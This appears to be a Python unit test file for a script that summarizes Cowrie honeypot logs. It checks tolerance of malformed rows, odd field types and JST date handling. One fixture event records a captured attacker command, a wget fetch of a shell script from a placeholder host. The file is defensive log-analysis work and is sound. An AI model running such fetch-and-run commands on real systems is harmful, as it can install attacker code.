"""Offline regressions for cowrie/summarize.py."""
import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

import summarize


class SummarizeCowrieTests(unittest.TestCase):
    def test_tolerates_non_object_rows_unhashable_fields_and_jst_overflow(self):
        lines = [
            "null\n",
            "[1, 2, 3]\n",
            "not-json\n",
            json.dumps({"timestamp": None, "eventid": "cowrie.session.connect"}),
            json.dumps({"timestamp": "9999-12-31T23:59:59Z", "eventid": "cowrie.session.connect"}),
            json.dumps({
                "timestamp": "2026-01-02T00:10:00Z",
                "eventid": "cowrie.session.connect",
                "src_ip": ["bad"],
                "session": {"bad": 1},
            }),
            json.dumps({
                "timestamp": "2026-01-02T00:11:00Z",
                "eventid": "cowrie.login.failed",
                "src_ip": "198.51.100.10",
                "session": "s1",
                "username": ["root"],
                "password": {"pw": 1},
            }),
            json.dumps({
                "timestamp": "2026-01-02T00:12:00Z",
                "eventid": "cowrie.command.input",
                "src_ip": "198.51.100.10",
                "session": "s1",
                "input": 12345,
            }),
            json.dumps({
                "timestamp": "2026-01-02T00:13:00Z",
                "eventid": "cowrie.command.input",
                "src_ip": "198.51.100.10",
                "session": "s1",
                "input": "wget http://example.invalid/a.sh",
            }),
            json.dumps({
                "timestamp": "2026-01-02T00:14:00Z",
                "eventid": "cowrie.session.file_download",
                "src_ip": "198.51.100.10",
                "session": "s1",
                "url": ["bad-url"],
            }),
        ]
        out = summarize.summarize_stream(lines, "2026-01-02")
        self.assertEqual(out["connects"], 1)
        self.assertEqual(out["unique_ips"], 1)
        self.assertEqual(out["sessions"], 1)
        self.assertEqual(out["login_failed"], 1)
        self.assertEqual(out["top_commands"], [("wget", 1)])
        self.assertEqual(out["downloads"], [{"url": "", "ip": "198.51.100.10"}])

    def test_cli_summarizes_target_jst_day(self):
        script = Path(__file__).with_name("summarize.py")
        with tempfile.TemporaryDirectory() as folder:
            log = Path(folder) / "cowrie.json"
            log.write_text(
                "\n".join([
                    "null",
                    json.dumps({
                        "timestamp": "2026-01-01T15:00:00Z",
                        "eventid": "cowrie.session.connect",
                        "src_ip": "198.51.100.20",
                        "session": "sess-1",
                    }),
                ]) + "\n",
                encoding="utf-8",
            )
            proc = subprocess.run(
                [sys.executable, str(script), str(log), "2026-01-02"],
                check=True,
                capture_output=True,
                text=True,
            )
        payload = json.loads(proc.stdout)
        self.assertEqual(payload["connects"], 1)
        self.assertEqual(payload["sessions"], 1)
        self.assertEqual(payload["top_ips"], [["198.51.100.20", 1]])


if __name__ == "__main__":
    unittest.main()
